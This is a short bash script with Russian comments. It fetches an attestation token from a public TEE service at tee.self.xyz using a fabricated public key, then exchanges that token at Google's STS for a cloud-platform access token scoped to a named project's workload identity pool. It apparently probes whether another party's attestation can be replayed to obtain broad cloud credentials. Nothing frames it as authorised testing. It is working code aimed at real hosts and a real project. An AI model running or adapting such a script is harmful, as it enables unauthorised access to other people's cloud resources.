set -eux
P=1025466915061
AUD="//iam.googleapis.com/projects/$P/locations/global/workloadIdentityPools/cs-pool/providers/attestation-verifier"
# валидный P-256 compressed key (33 байта, начинается с 0x02)
PK='[2,43,153,135,16,164,128,246,31,105,144,141,235,113,240,40,72,40,212,171,148,118,45,99,172,135,113,192,0,110,27,133,175]'
UUID=$(cat /proc/sys/kernel/random/uuid)
HELLO=$(curl -s -X POST https://tee.self.xyz/ -H "content-type: application/json" \
  -d "{\"jsonrpc\":\"2.0\",\"method\":\"openpassport_hello\",\"params\":{\"user_pubkey\":$PK,\"uuid\":\"$UUID\"},\"id\":1}")
echo "HELLO len: ${#HELLO}"
echo "$HELLO" | python3 -c "
import sys,json
d=json.load(sys.stdin)
if 'result' in d:
    att=bytes(d['result']['attestation'])
    open('/tmp/tee_att.bin','wb').write(att)
    print('att bytes:', len(att))
else:
    print('ERROR:', d.get('error'))
"
TOK=$(cat /tmp/tee_att.bin)
echo "token head: ${TOK:0:40}"
RESP=$(curl -s -X POST "https://sts.googleapis.com/v1/token" -H "content-type: application/json" \
  -d "{\"audience\":\"$AUD\",\"grantType\":\"urn:ietf:params:oauth:grant-type:token-exchange\",\"requestedTokenType\":\"urn:ietf:params:oauth:token-type:access_token\",\"scope\":\"https://www.googleapis.com/auth/cloud-platform\",\"subjectTokenType\":\"urn:ietf:params:oauth:token-type:jwt\",\"subjectToken\":\"$TOK\"}")
echo "STS => $RESP"
